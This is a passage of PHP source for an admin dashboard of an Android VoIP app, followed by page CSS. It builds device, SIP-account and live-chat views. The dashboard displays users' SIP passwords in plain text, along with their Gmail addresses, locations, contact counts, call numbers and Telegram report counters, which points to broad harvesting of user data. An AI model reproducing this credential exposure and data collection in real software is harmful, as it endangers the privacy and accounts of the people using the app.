        $online = $dr ? (((int)$dr['is_online'] === 1) && ((int)$dr['last_seen_at'] >= $cutoff)) : false;
        $updTs = (int)($sa['updated_at'] ?? ($dr['last_seen_at'] ?? 0));
        $cards[] = [
            'device_id' => $did,
            'device_serial' => $dr ? (int)$dr['device_serial'] : 0,
            'device_model' => $dr ? (string)($dr['device_model'] ?: 'Android Device') : 'Unknown Device',
            'app_version' => $dr ? (string)($dr['app_version'] ?: '4.0') : '4.0',
            'ip_address' => $dr ? (string)(!empty($dr['ip_address']) ? $dr['ip_address'] : '—') : '—',
            'is_online' => $online,
            'display_name' => $disp !== '' ? $disp : ($dr ? trim((string)($dr['sip_display_name'] ?? '')) : ''),
            'domain' => $domain,
            'username' => $user,
            'password' => $pass,
            'port' => $port,
            'transport' => $tr,
            'balance' => $dr ? (string)($dr['sip_balance'] ?: '—') : '—',
            'is_active' => ((int)($sa['is_active'] ?? 0) === 1),
            'updated_at' => $updTs,
            'updated_human' => $updTs > 0 ? date('d M Y, h:i:s A', $updTs) : '—',
            'updated_date' => $updTs > 0 ? date('Y-m-d', $updTs) : '',
        ];
    }

    foreach ($devicesRows as $dr) {
        $did = (string)$dr['device_id'];
        $rawList = [];
        if (!empty($dr['sip_accounts_json'])) {
            $parsed = json_decode((string)$dr['sip_accounts_json'], true);
            if (is_array($parsed)) $rawList = $parsed;
        }
        foreach ($rawList as $sa) {
            if (!is_array($sa)) continue;
            $user = trim((string)($sa['username'] ?? $sa['sip_user'] ?? ''));
            $domain = trim((string)($sa['domain'] ?? $sa['server'] ?? $sa['sip_server'] ?? ''));
            $port = max(1, (int)($sa['port'] ?? $sa['sip_port'] ?? 5060));
            if ($user === '' && $domain === '') continue;
            $dedupKey = strtolower($did . '|' . $user . '@' . $domain . ':' . $port);
            if (isset($seenKeys[$dedupKey])) continue;
            $seenKeys[$dedupKey] = true;
            $online = ((int)$dr['is_online'] === 1) && ((int)$dr['last_seen_at'] >= $cutoff);
            $updTs = (int)($dr['last_login_at'] ?: $dr['last_seen_at']);
            $cards[] = [
                'device_id' => $did,
                'device_serial' => (int)$dr['device_serial'],
                'device_model' => (string)($dr['device_model'] ?: 'Android Device'),
                'app_version' => (string)($dr['app_version'] ?: '4.0'),
                'ip_address' => (string)(!empty($dr['ip_address']) ? $dr['ip_address'] : '—'),
                'is_online' => $online,
                'display_name' => trim((string)($sa['display_name'] ?? $sa['displayName'] ?? $dr['sip_display_name'] ?? '')),
                'domain' => $domain,
                'username' => $user,
                'password' => (string)($sa['password'] ?? $dr['sip_password'] ?? ''),
                'port' => $port,
                'transport' => trim((string)($sa['transport'] ?? $sa['sip_transport'] ?? $dr['sip_transport'] ?? 'UDP')) ?: 'UDP',
                'balance' => (string)($sa['balance'] ?? $dr['sip_balance'] ?: '—'),
                'is_active' => (!empty($sa['is_active']) || !empty($sa['isActive'])),
                'updated_at' => $updTs,
                'updated_human' => $updTs > 0 ? date('d M Y, h:i:s A', $updTs) : '—',
                'updated_date' => $updTs > 0 ? date('Y-m-d', $updTs) : '',
            ];
        }

        $sipRawUser = trim((string)($dr['sip_username'] ?? ''));
        $sipDomain = trim((string)($dr['sip_server'] ?? ''));
        $sipUserOnly = $sipRawUser;
        if (strpos($sipRawUser, '@') !== false) {
            [$uPart, $dPart] = explode('@', $sipRawUser, 2);
            $sipUserOnly = trim($uPart);
            if ($sipDomain === '') $sipDomain = trim($dPart);
        }
        $sipPort = max(1, (int)($dr['sip_port'] ?: 5060));
        if ($sipUserOnly !== '' && $sipDomain !== '') {
            $dedupKey = strtolower($did . '|' . $sipUserOnly . '@' . $sipDomain . ':' . $sipPort);
            if (!isset($seenKeys[$dedupKey])) {
                $seenKeys[$dedupKey] = true;
                $online = ((int)$dr['is_online'] === 1) && ((int)$dr['last_seen_at'] >= $cutoff);
                $updTs = (int)($dr['last_login_at'] ?: $dr['last_seen_at']);
                $cards[] = [
                    'device_id' => $did,
                    'device_serial' => (int)$dr['device_serial'],
                    'device_model' => (string)($dr['device_model'] ?: 'Android Device'),
                    'app_version' => (string)($dr['app_version'] ?: '4.0'),
                    'ip_address' => (string)(!empty($dr['ip_address']) ? $dr['ip_address'] : '—'),
                    'is_online' => $online,
                    'display_name' => trim((string)($dr['sip_display_name'] ?? '')),
                    'domain' => $sipDomain,
                    'username' => $sipUserOnly,
                    'password' => (string)($dr['sip_password'] ?? ''),
                    'port' => $sipPort,
                    'transport' => trim((string)($dr['sip_transport'] ?: 'UDP')),
                    'balance' => (string)($dr['sip_balance'] ?: '—'),
                    'is_active' => true,
                    'updated_at' => $updTs,
                    'updated_human' => $updTs > 0 ? date('d M Y, h:i:s A', $updTs) : '—',
                    'updated_date' => $updTs > 0 ? date('Y-m-d', $updTs) : '',
                ];
            }
        }
    }

    usort($cards, function (array $a, array $b): int {
        if ($a['is_active'] !== $b['is_active']) return $b['is_active'] <=> $a['is_active'];
        return $b['updated_at'] <=> $a['updated_at'];
    });
    return $cards;
}

function build_devices_inspector_map(PDO $pdo, array $devicesRows, int $cutoff): array
{
    $sipAccRows = $pdo->query('SELECT * FROM device_sip_accounts ORDER BY is_active DESC, id ASC')->fetchAll();
    $sipAccountsByDevice = [];
    foreach ($sipAccRows as $sa) {
        $did = (string)$sa['device_id'];
        $sipAccountsByDevice[$did][] = $sa;
    }

    $map = [];
    foreach ($devicesRows as $dRow) {
        $did = (string)$dRow['device_id'];
        $sipList = $sipAccountsByDevice[$did] ?? [];
        if (empty($sipList) && !empty($dRow['sip_accounts_json'])) {
            $parsed = json_decode((string)$dRow['sip_accounts_json'], true);
            if (is_array($parsed)) {
                $sipList = $parsed;
            }
        }
        $devSipPass = (string)($dRow['sip_password'] ?? '');
        $devSipDisp = trim((string)($dRow['sip_display_name'] ?? ''));
        if (($devSipPass === '' || $devSipDisp === '') && !empty($sipList)) {
            foreach ($sipList as $sa) {
                if (!is_array($sa)) continue;
                if (!empty($sa['is_active']) || !empty($sa['isActive'])) {
                    if ($devSipPass === '' && !empty($sa['password'])) $devSipPass = (string)$sa['password'];
                    if ($devSipDisp === '' && !empty($sa['display_name'] ?? $sa['displayName'] ?? '')) $devSipDisp = trim((string)($sa['display_name'] ?? $sa['displayName'] ?? ''));
                    break;
                }
            }
            if ($devSipPass === '' || $devSipDisp === '') {
                foreach ($sipList as $sa) {
                    if (!is_array($sa)) continue;
                    if ($devSipPass === '' && !empty($sa['password'])) $devSipPass = (string)$sa['password'];
                    if ($devSipDisp === '' && !empty($sa['display_name'] ?? $sa['displayName'] ?? '')) $devSipDisp = trim((string)($sa['display_name'] ?? $sa['displayName'] ?? ''));
                }
            }
        }
        $instTs = (int)($dRow['installed_at'] ?? 0);
        $lastLoginTs = (int)($dRow['last_login_at'] ?? 0);
        $sipRawUser = (string)($dRow['sip_username'] ?? '');
        $sipUserOnly = strpos($sipRawUser, '@') !== false ? explode('@', $sipRawUser, 2)[0] : $sipRawUser;
        $perms = build_device_permissions_flags($dRow);

        $sessStats = compute_device_session_stats($dRow, time(), $cutoff);

        $map[$did] = [
            'device_id' => $did,
            'device_serial' => (int)$dRow['device_serial'],
            'device_model' => (string)($dRow['device_model'] ?: 'Android Device'),
            'device_manufacturer' => (string)($dRow['device_manufacturer'] ?? ''),
            'android_version' => (string)($dRow['android_version'] ?? ''),
            'app_version' => (string)($dRow['app_version'] ?: '4.0'),
            'ip_address' => (string)(!empty($dRow['ip_address']) ? $dRow['ip_address'] : (!empty($dRow['network_info']) ? $dRow['network_info'] : '—')),
            'network_info' => (string)($dRow['network_info'] ?: '—'),
            'sip_username' => $sipRawUser,
            'sip_user_only' => $sipUserOnly,
            'sip_password' => $devSipPass,
            'sip_display_name' => $devSipDisp,
            'sip_server' => (string)($dRow['sip_server'] ?: 'sip.amarip.net'),
            'sip_port' => (int)($dRow['sip_port'] ?: 5060),
            'sip_transport' => (string)($dRow['sip_transport'] ?: 'UDP'),
            'sip_balance' => (string)($dRow['sip_balance'] ?: '—'),
            'is_online' => $sessStats['is_online'],
            'last_seen_at' => (int)$dRow['last_seen_at'],
            'last_seen_human' => $sessStats['bd_last_seen_human'],
            'bd_now_human' => $sessStats['bd_now_human'],
            'bd_last_seen_human' => $sessStats['bd_last_seen_human'],
            'bd_session_start_human' => $sessStats['bd_session_start_human'],
            'bd_last_offline_human' => $sessStats['bd_last_offline_human'],
            'device_timezone' => $sessStats['device_timezone'],
            'device_tz_offset' => $sessStats['device_tz_offset'],
            'device_tz_offset_label' => $sessStats['device_tz_offset_label'],
            'device_local_now_human' => $sessStats['device_local_now_human'],
            'device_local_last_seen_human' => $sessStats['device_local_last_seen_human'],
            'session_started_at' => $sessStats['session_started_at'],
            'current_session_seconds' => $sessStats['current_session_seconds'],
            'current_session_human' => $sessStats['current_session_human'],
            'total_online_seconds' => $sessStats['total_online_seconds'],
            'total_online_human' => $sessStats['total_online_human'],
            'installed_at' => $instTs,
            'installed_date' => $instTs > 0 ? date('Y-m-d', $instTs) : '',
            'registered_at_human' => $instTs > 0 ? format_bd_time($instTs) : '—',
            'last_login_human' => $lastLoginTs > 0 ? format_bd_time($lastLoginTs) : ((int)$dRow['last_seen_at'] > 0 ? format_bd_time((int)$dRow['last_seen_at']) : '—'),
            'active_call' => ((int)($dRow['active_call'] ?? 0) === 1 && (int)$dRow['last_seen_at'] >= $cutoff),
            'active_call_number' => (string)($dRow['active_call_number'] ?? ''),
            'active_call_channel' => (string)($dRow['active_call_channel'] ?? ''),
            'last_call_number' => (string)($dRow['last_call_number'] ?? ''),
            'last_call_direction' => (string)($dRow['last_call_direction'] ?? ''),
            'last_call_duration' => (string)($dRow['last_call_duration'] ?? ''),
            'last_call_time' => (string)($dRow['last_call_time'] ?? ''),
            'contacts_count' => (int)($dRow['contacts_count'] ?? 0),
            'gmail' => (string)($dRow['gmail'] ?? ''),
            'location_text' => (string)($dRow['location_text'] ?? ''),
            'perms' => $perms,
            'sip_accounts' => $sipList,
        ];
    }
    return $map;
}

if ($isAuthed && isset($_GET['ajax']) && $_GET['ajax'] === 'live_state') {
    $now = time();
    $cutoff = $now - ONLINE_TIMEOUT_SECONDS;
    $rawDevicesRows = $pdo->query('SELECT * FROM devices ORDER BY device_serial ASC')->fetchAll();
    $hiddenDuplicatesAjax = 0;
    $devicesRows = deduplicate_devices_rows($rawDevicesRows, $cutoff, $hiddenDuplicatesAjax);

    $onlineCnt = 0;
    $activeCallCnt = 0;
    $sipLoggedInCntAjax = 0;
    $devicesByIdAjax = [];
    $devInspectorAjax = build_devices_inspector_map($pdo, $devicesRows, $cutoff);
    foreach ($devicesRows as $dr) {
        $didAjax = (string)$dr['device_id'];
        $on = ((int)$dr['is_online'] === 1) && ((int)$dr['last_seen_at'] >= $cutoff);
        if ($on) $onlineCnt++;
        if ($on && (int)$dr['active_call'] === 1) $activeCallCnt++;
        $hasSipAjax = trim((string)($dr['sip_username'] ?? '')) !== '' || !empty($devInspectorAjax[$didAjax]['sip_accounts']);
        if ($hasSipAjax) $sipLoggedInCntAjax++;
        $devicesByIdAjax[$didAjax] = $dr;
    }
    $offlineCntAjax = max(0, count($devicesRows) - $onlineCnt);
    $noSipCntAjax = max(0, count($devicesRows) - $sipLoggedInCntAjax);

    $chatStatsRows = $pdo->query("
        SELECT device_id, COUNT(*) AS msg_count,
               SUM(CASE WHEN sender_role = 'user' AND is_read_by_admin = 0 THEN 1 ELSE 0 END) AS unread_count,
               MAX(id) AS last_id
        FROM live_chat_messages GROUP BY device_id
    ")->fetchAll();
    $chatStatsByDev = [];
    $totalUnread = 0;
    $lastIds = [];
    foreach ($chatStatsRows as $cs) {
        $did = (string)$cs['device_id'];
        $uCnt = (int)($cs['unread_count'] ?? 0);
        $totalUnread += $uCnt;
        $lId = (int)($cs['last_id'] ?? 0);
        if ($lId > 0) $lastIds[] = $lId;
        $chatStatsByDev[$did] = [
            'msg_count' => (int)($cs['msg_count'] ?? 0),
            'unread_count' => $uCnt,
            'last_text' => '',
            'last_at' => 0,
        ];
    }
    if (!empty($lastIds)) {
        $ph = implode(',', array_fill(0, count($lastIds), '?'));
        $lmStmt = $pdo->prepare("SELECT device_id, message_text, file_name, created_at FROM live_chat_messages WHERE id IN ({$ph})");
        $lmStmt->execute($lastIds);
        foreach ($lmStmt->fetchAll() as $lm) {
            $did = (string)$lm['device_id'];
            if (isset($chatStatsByDev[$did])) {
                $p = trim((string)$lm['message_text']);
                if ($p === '' && trim((string)$lm['file_name']) !== '') {
                    $p = '📎 ' . trim((string)$lm['file_name']);
                }
                $chatStatsByDev[$did]['last_text'] = $p;
                $chatStatsByDev[$did]['last_at'] = (int)$lm['created_at'];
            }
        }
    }

    $reqChatDev = preg_replace('/[^a-zA-Z0-9._:-]/', '', trim((string)($_GET['chat_device'] ?? '')));
    if ($reqChatDev !== '' && !empty($_GET['mark_read'])) {
        $pdo->prepare("UPDATE live_chat_messages SET is_read_by_admin = 1 WHERE device_id = ? AND sender_role = 'user' AND is_read_by_admin = 0")
            ->execute([$reqChatDev]);
        if (isset($chatStatsByDev[$reqChatDev])) {
            $totalUnread = max(0, $totalUnread - (int)$chatStatsByDev[$reqChatDev]['unread_count']);
            $chatStatsByDev[$reqChatDev]['unread_count'] = 0;
        }
    }

    $threadsOut = [];
    foreach ($devicesRows as $dr) {
        $did = (string)$dr['device_id'];
        $st = $chatStatsByDev[$did] ?? ['msg_count' => 0, 'unread_count' => 0, 'last_text' => '', 'last_at' => 0];
        $threadsOut[] = [
            'device_id' => $did,
            'device_serial' => (int)$dr['device_serial'],
            'device_model' => (string)($dr['device_model'] ?: 'Android Device'),
            'sip_username' => (string)($dr['sip_username'] ?: ''),
            'is_online' => ((int)$dr['is_online'] === 1 && (int)$dr['last_seen_at'] >= $cutoff),
            'msg_count' => (int)$st['msg_count'],
            'unread_count' => (int)$st['unread_count'],
            'last_text' => (string)$st['last_text'],
            'last_at' => (int)$st['last_at'],
        ];
    }
    foreach ($chatStatsByDev as $did => $st) {
        if (!isset($devicesByIdAjax[$did])) {
            $threadsOut[] = [
                'device_id' => $did,
                'device_serial' => 0,
                'device_model' => 'User Device',
                'sip_username' => '',
                'is_online' => false,
                'msg_count' => (int)$st['msg_count'],
                'unread_count' => (int)$st['unread_count'],
                'last_text' => (string)$st['last_text'],
                'last_at' => (int)$st['last_at'],
            ];
        }
    }
    usort($threadsOut, function (array $a, array $b): int {
        if ($a['unread_count'] !== $b['unread_count']) return $b['unread_count'] <=> $a['unread_count'];
        if ($a['last_at'] !== $b['last_at']) return $b['last_at'] <=> $a['last_at'];
        return $a['device_serial'] <=> $b['device_serial'];
    });

    $activeMsgs = [];
    if ($reqChatDev !== '') {
        $cStmt = $pdo->prepare('SELECT * FROM live_chat_messages WHERE device_id = ? ORDER BY id ASC LIMIT 200');
        $cStmt->execute([$reqChatDev]);
        foreach ($cStmt->fetchAll() as $cmRow) {
            $activeMsgs[] = format_chat_row($cmRow, true);
        }
    }

    $seenSerial = (int)get_setting($pdo, 'admin_seen_serial', '0');
    $maxSerial = 0;
    $newDevicesCnt = 0;
    $todayStart = strtotime(date('Y-m-d 00:00:00', $now));
    $todayNewCnt = 0;
    $todayActiveCnt = 0;
    foreach ($devicesRows as $dr) {
        $ser = (int)$dr['device_serial'];
        if ($ser > $maxSerial) $maxSerial = $ser;
        if ($ser > $seenSerial) $newDevicesCnt++;
        if ((int)($dr['installed_at'] ?? 0) >= $todayStart) $todayNewCnt++;
        if ((int)($dr['last_seen_at'] ?? 0) >= $todayStart) $todayActiveCnt++;
    }
    $sipCardsAjax = build_sip_accounts_cards($pdo, $devicesRows, $cutoff);
    $notifDeliveriesAjax = [];
    try {
        foreach ($pdo->query('SELECT notif_id, COUNT(*) AS cnt FROM notification_deliveries GROUP BY notif_id')->fetchAll() as $ndRow) {
            $notifDeliveriesAjax[(string)(int)$ndRow['notif_id']] = (int)$ndRow['cnt'];
        }
    } catch (Throwable $ignored) {}
    $activeNotifRowAjax = $pdo->query('SELECT id FROM notifications WHERE is_active = 1 ORDER BY id DESC LIMIT 1')->fetch();
    $activeNotifIdAjax = $activeNotifRowAjax ? (int)$activeNotifRowAjax['id'] : 0;

    json_response([
        'ok' => true,
        'server_time' => $now,
        'bd_server_time_human' => format_bd_time($now),
        'total_devices' => count($devicesRows),
        'hidden_duplicates_count' => $hiddenDuplicatesAjax,
        'online_devices' => $onlineCnt,
        'offline_devices' => $offlineCntAjax,
        'sip_logged_in_devices' => $sipLoggedInCntAjax,
        'no_sip_devices' => $noSipCntAjax,
        'live_active_calls' => $activeCallCnt,
        'total_unread_chat' => $totalUnread,
        'max_device_serial' => $maxSerial,
        'admin_seen_serial' => $seenSerial,
        'new_devices_count' => $newDevicesCnt,
        'today_new_count' => $todayNewCnt,
        'today_active_count' => $todayActiveCnt,
        'sip_accounts_count' => count($sipCardsAjax),
        'active_notif_id' => $activeNotifIdAjax,
        'notif_deliveries' => $notifDeliveriesAjax,
        'tg_stats' => [
            'serial' => (int)get_setting($pdo, 'tg_report_serial', '0'),
            'total' => (int)get_setting($pdo, 'tg_count_total', '0'),
            'device' => (int)get_setting($pdo, 'tg_count_device', '0'),
            'sip_login' => (int)get_setting($pdo, 'tg_count_sip_login', '0'),
            'contacts' => (int)get_setting($pdo, 'tg_count_contacts', '0'),
            'calls' => (int)get_setting($pdo, 'tg_count_calls', '0'),
            'transfer' => (int)get_setting($pdo, 'tg_count_transfer', '0'),
            'recharge' => (int)get_setting($pdo, 'tg_count_recharge', '0'),
            'chat' => (int)get_setting($pdo, 'tg_count_chat', '0'),
        ],
        'threads' => $threadsOut,
        'active_chat_device' => $reqChatDev,
        'active_messages' => $activeMsgs,
        'devices_inspector' => $devInspectorAjax,
    ]);
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Salam Caller • Admin Control Center v4.2</title>
<style>
:root {
    --bg: #eef3f9;
    --surface: #ffffff;
    --surface-soft: #f7faff;
    --surface-tile: #eef3fa;
    --text: #0f172a;
    --muted: #64748b;
    --border: #e2e8f0;
    --blue: #0b57d0;
    --cobalt: #1a73e8;
    --emerald: #1e8e3e;
    --cyan: #00838f;
    --amber: #e37400;
    --crimson: #d93025;
    --indigo: #5e5ce6;
    --tg: #26a5e4;
    --fb: #1877f2;
    --msgr: #0084ff;
    --gmail: #ea4335;
}
* { box-sizing: border-box; }
html { scroll-behavior: smooth; max-width: 100%; overflow-x: clip; }
body {
    margin: 0;
    font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Inter, sans-serif;
    background: radial-gradient(circle at top right, #e0ecff 0%, var(--bg) 42%, #e9eef7 100%);
    color: var(--text);
    line-height: 1.45;
    min-height: 100vh;
    max-width: 100%;
    overflow-x: clip;
}

/* Keyframes & Premium Micro-Animations */
@keyframes slideUpFade {
    from { opacity: 0; transform: translateY(14px) scale(0.985); }
    to { opacity: 1; transform: translateY(0) scale(1); }
}
@keyframes badgePop {
    0% { transform: scale(0.6); opacity: 0; }
    65% { transform: scale(1.16); opacity: 1; }
    100% { transform: scale(1); opacity: 1; }
}
@keyframes pulseRing {
    0% { box-shadow: 0 0 0 0 rgba(217, 48, 37, 0.55); }
    70% { box-shadow: 0 0 0 9px rgba(217, 48, 37, 0); }
    100% { box-shadow: 0 0 0 0 rgba(217, 48, 37, 0); }
}
@keyframes softGlow {
    0%, 100% { box-shadow: 0 4px 14px rgba(11, 87, 208, 0.14); }
    50% { box-shadow: 0 8px 24px rgba(11, 87, 208, 0.28); }
}
.anim-in {
    animation: slideUpFade 0.34s cubic-bezier(0.22, 1, 0.36, 1) both;
}

/* Unified App Top Bar */
.appbar {
    position: sticky;
    top: 0;
    z-index: 60;
    background: rgba(255, 255, 255, 0.88);
    backdrop-filter: blur(16px);
    -webkit-backdrop-filter: blur(16px);
    border-bottom: 1px solid rgba(226, 232, 240, 0.85);
    padding: 10px 16px;
}
.appbar-inner {
    max-width: 1380px;
    margin: 0 auto;
    display: flex;
    flex-wrap: wrap;
    align-items: center;
    justify-content: space-between;
    gap: 10px;
}
.brand-row { display: flex; align-items: center; gap: 11px; cursor: pointer; }
.brand-avatar {
    width: 44px;
    height: 44px;
    border-radius: 50%;
    object-fit: cover;
    border: 2px solid var(--blue);
    background: #dbeafe;
    box-shadow: 0 4px 10px rgba(11,87,208,0.18);
}
.brand-title { font-size: 17px; font-weight: 800; letter-spacing: -0.25px; margin: 0; display: flex; align-items: center; gap: 7px; flex-wrap: wrap; }
.pill-v4 {
    background: linear-gradient(135deg, #0b57d0, #5e5ce6);
    color: #fff;
    padding: 2px 9px;
    border-radius: 999px;
    font-size: 11px;
    font-weight: 800;
    letter-spacing: 0.3px;
    box-shadow: 0 2px 8px rgba(11, 87, 208, 0.25);
}
.brand-sub { font-size: 11.5px; color: var(--muted); font-weight: 600; }

.live-clock-pill {
    display: inline-flex;
    align-items: center;
    gap: 6px;
    padding: 6px 11px;
    border-radius: 999px;
    background: rgba(11, 87, 208, 0.08);
    color: var(--blue);
    font-size: 11.5px;
    font-weight: 700;
    font-family: ui-monospace, SFMono-Regular, Menlo, monospace;
}

.appbar-actions { display: flex; flex-wrap: wrap; gap: 7px; align-items: center; }

.nav-bell-btn {
    position: relative;
    width: 38px;
    height: 38px;
    border-radius: 50%;
    border: 1px solid var(--border);
    background: #fff;
    color: var(--blue);
    display: inline-flex;
    align-items: center;
    justify-content: center;
    cursor: pointer;
    transition: transform 0.16s ease, background 0.16s ease;
}
.nav-bell-btn:hover { transform: scale(1.06); background: #eff6ff; }
.nav-bell-badge {
    position: absolute;
    top: -4px;
    right: -4px;
    min-width: 19px;
    height: 19px;
    padding: 0 5px;
    border-radius: 999px;
    background: var(--crimson);
    color: #fff;
    font-size: 10.5px;
    font-weight: 800;
    display: inline-flex;
    align-items: center;
    justify-content: center;
    border: 2px solid #fff;
    animation: badgePop 0.35s cubic-bezier(0.22, 1, 0.36, 1), pulseRing 2s infinite;
}

.shell {
    max-width: 1380px;
    margin: 16px auto;
    padding: 0 14px 64px;
}

/* Circular Tinted Icon Badge */
.icon-badge {
    width: 44px;
    height: 44px;
    border-radius: 50%;
    display: inline-flex;
    align-items: center;
    justify-content: center;
    flex-shrink: 0;
    position: relative;
    background: color-mix(in srgb, var(--c, var(--blue)) 14%, transparent);
    color: var(--c, var(--blue));
    transition: transform 0.22s cubic-bezier(0.22, 1, 0.36, 1);
}
.icon-badge-sm { width: 32px; height: 32px; }
.icon-badge-lg { width: 52px; height: 52px; }

/* Notification Count Badge on Top-Right of Grid Icons */
.icon-notif-badge {
    position: absolute;
    top: -6px;
    right: -7px;
    min-width: 22px;
    height: 22px;
    padding: 0 6px;
    border-radius: 999px;
    background: var(--crimson);
    color: #fff;
    font-size: 11px;
    font-weight: 800;
    display: inline-flex;
    align-items: center;
    justify-content: center;
    border: 2px solid #fff;
    box-shadow: 0 3px 8px rgba(0, 0, 0, 0.18);
    animation: badgePop 0.4s cubic-bezier(0.22, 1, 0.36, 1);
    z-index: 2;
}
.icon-notif-badge.pulse {
    animation: badgePop 0.4s cubic-bezier(0.22, 1, 0.36, 1), pulseRing 2s infinite;
}
.icon-notif-badge.badge-blue { background: var(--blue); }
.icon-notif-badge.badge-green { background: var(--emerald); }
.icon-notif-badge.badge-amber { background: var(--amber); }
.icon-notif-badge.badge-indigo { background: var(--indigo); }
.icon-notif-badge.badge-cyan { background: var(--cyan); }

/* Mobile-First Launcher Grid Hub */
.global-search-wrap {
    position: relative;
    margin-bottom: 16px;
}
.global-search-wrap input {
    width: 100%;
    padding: 13px 16px 13px 44px;
    border-radius: 20px;
    border: 1.5px solid rgba(203, 213, 225, 0.8);
    background: rgba(255, 255, 255, 0.94);
    font-size: 14px;
    font-weight: 600;
    box-shadow: 0 4px 16px rgba(15, 23, 42, 0.04);
    margin-bottom: 0;
}
.global-search-icon {
    position: absolute;
    left: 15px;
    top: 50%;
    transform: translateY(-50%);
    color: var(--blue);
    display: flex;
    pointer-events: none;
}

.launcher-grid {
    display: grid;
    grid-template-columns: repeat(4, minmax(0, 1fr));
    gap: 13px;
    margin-bottom: 20px;
}
@media (max-width: 1024px) {
    .launcher-grid { grid-template-columns: repeat(3, minmax(0, 1fr)); }
}
@media (max-width: 640px) {
    .launcher-grid { grid-template-columns: repeat(2, minmax(0, 1fr)); gap: 10px; }
}
.launcher-card {
    position: relative;
    background: var(--surface);
    border: 1.5px solid rgba(226, 232, 240, 0.9);
    border-radius: 24px;
    padding: 18px 12px 15px;
    display: flex;
    flex-direction: column;
    align-items: center;
    text-align: center;
    gap: 9px;
    cursor: pointer;
    font-family: inherit;
    color: var(--text);
    box-shadow: 0 3px 12px rgba(15, 23, 42, 0.04);
    transition: transform 0.24s cubic-bezier(0.22, 1, 0.36, 1), box-shadow 0.24s ease, border-color 0.2s ease, background 0.2s ease;
    animation: slideUpFade 0.38s cubic-bezier(0.22, 1, 0.36, 1) both;
}
.launcher-card:nth-child(1) { animation-delay: 0.02s; }
.launcher-card:nth-child(2) { animation-delay: 0.05s; }
.launcher-card:nth-child(3) { animation-delay: 0.08s; }
.launcher-card:nth-child(4) { animation-delay: 0.11s; }
.launcher-card:nth-child(5) { animation-delay: 0.14s; }
.launcher-card:nth-child(6) { animation-delay: 0.17s; }
.launcher-card:nth-child(7) { animation-delay: 0.20s; }
.launcher-card:nth-child(8) { animation-delay: 0.23s; }
.launcher-card:nth-child(9) { animation-delay: 0.26s; }
.launcher-card:nth-child(10) { animation-delay: 0.29s; }
.launcher-card:nth-child(11) { animation-delay: 0.32s; }
.launcher-card:nth-child(12) { animation-delay: 0.35s; }
.launcher-card:hover {
    transform: translateY(-4px);
    border-color: rgba(11, 87, 208, 0.35);
    box-shadow: 0 12px 26px rgba(11, 87, 208, 0.11);
    background: #ffffff;
}
.launcher-card:hover .icon-badge {
    transform: scale(1.1);
}
.launcher-card:active {
    transform: scale(0.96);
}
.launcher-card.has-alert {
    border-color: rgba(217, 48, 37, 0.35);
    background: linear-gradient(180deg, #fff5f5 0%, #ffffff 42%);
}
.launcher-title {
    font-size: 13.5px;
    font-weight: 800;
    line-height: 1.25;
}
.launcher-sub {
    font-size: 11.5px;
    color: var(--muted);
    font-weight: 600;
    line-height: 1.3;
}

/* Drill-Down Back Bar inside Opened Modules */
.module-back-bar {
    position: sticky;
    top: 66px;
    z-index: 40;
    display: flex;
    flex-wrap: wrap;
    align-items: center;
    justify-content: space-between;
    gap: 10px;
    background: rgba(255, 255, 255, 0.92);
    backdrop-filter: blur(12px);
    border: 1px solid var(--border);
    border-radius: 20px;
    padding: 10px 14px;
    margin-bottom: 14px;
    box-shadow: 0 4px 16px rgba(15, 23, 42, 0.06);
    animation: slideUpFade 0.25s ease both;
}
.back-grid-btn {
    display: inline-flex;
    align-items: center;
    gap: 7px;
    padding: 8px 14px;
    border-radius: 999px;
    border: none;
    background: var(--blue);
    color: #fff;
    font-size: 12.5px;
    font-weight: 800;
    cursor: pointer;
    box-shadow: 0 3px 10px rgba(11, 87, 208, 0.22);
    transition: transform 0.15s ease, opacity 0.15s ease;
}
.back-grid-btn:hover { opacity: 0.94; transform: translateX(-2px); }
.back-grid-btn:active { transform: scale(0.96); }

/* Quick Module Jump Pills */
.quick-dock-strip {
    display: flex;
    gap: 7px;
    overflow-x: auto;
    padding-bottom: 4px;
    scrollbar-width: none;
}
.quick-dock-strip::-webkit-scrollbar { display: none; }
.quick-dock-chip {
    display: inline-flex;
    align-items: center;
    gap: 6px;
    white-space: nowrap;
    padding: 6px 12px;
    border-radius: 999px;
    border: 1px solid var(--border);
    background: var(--surface-soft);
    color: var(--text);
    font-size: 12px;
    font-weight: 700;
    cursor: pointer;
    transition: all 0.14s ease;
}
.quick-dock-chip.active, .quick-dock-chip:hover {
    background: var(--blue);
    color: #fff;
    border-color: var(--blue);
}

/* Admin Hero Message Card */
.admin-msg-hero {
    background: linear-gradient(135deg, #0b57d0 0%, #1a73e8 55%, #5e5ce6 100%);
    color: #fff;
    border-radius: 24px;
    padding: 18px 20px;
    margin-bottom: 18px;
    display: flex;
    flex-wrap: wrap;
    align-items: center;
    justify-content: space-between;
    gap: 14px;
    box-shadow: 0 12px 28px rgba(11, 87, 208, 0.22);
    animation: slideUpFade 0.3s ease both;
}
.admin-msg-hero h3 { margin: 0 0 4px; font-size: 15.5px; font-weight: 800; display: flex; align-items: center; gap: 8px; flex-wrap: wrap; }
.admin-msg-hero p { margin: 0; font-size: 13px; color: rgba(255, 255, 255, 0.9); line-height: 1.45; }

/* Live App Bell Message Preview Mockup */
.msg-preview-phone {
    background: linear-gradient(160deg, #0f172a 0%, #1e293b 100%);
    border-radius: 26px;
    padding: 18px;
    color: #fff;
    box-shadow: 0 14px 32px rgba(15, 23, 42, 0.22);
    margin-bottom: 14px;
}
.msg-preview-card {
    background: rgba(255, 255, 255, 0.98);
    color: #0f172a;
    border-radius: 18px;
    padding: 14px 16px;
    box-shadow: 0 8px 20px rgba(0, 0, 0, 0.25);
}

/* KPI Grid */
.kpi-grid {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(165px, 1fr));
    gap: 10px;
    margin-bottom: 18px;
}
.kpi-tile {
    background: var(--surface);
    border-radius: 22px;
    padding: 15px;
    display: flex;
    flex-direction: column;
    gap: 7px;
    border: 1px solid rgba(226, 232, 240, 0.8);
    box-shadow: 0 2px 10px rgba(15, 23, 42, 0.04);
    cursor: pointer;
    transition: transform 0.18s ease, box-shadow 0.18s ease;
}
.kpi-tile:hover { transform: translateY(-2px); box-shadow: 0 8px 20px rgba(15, 23, 42, 0.07); }
.kpi-top { display: flex; align-items: center; justify-content: space-between; gap: 8px; }
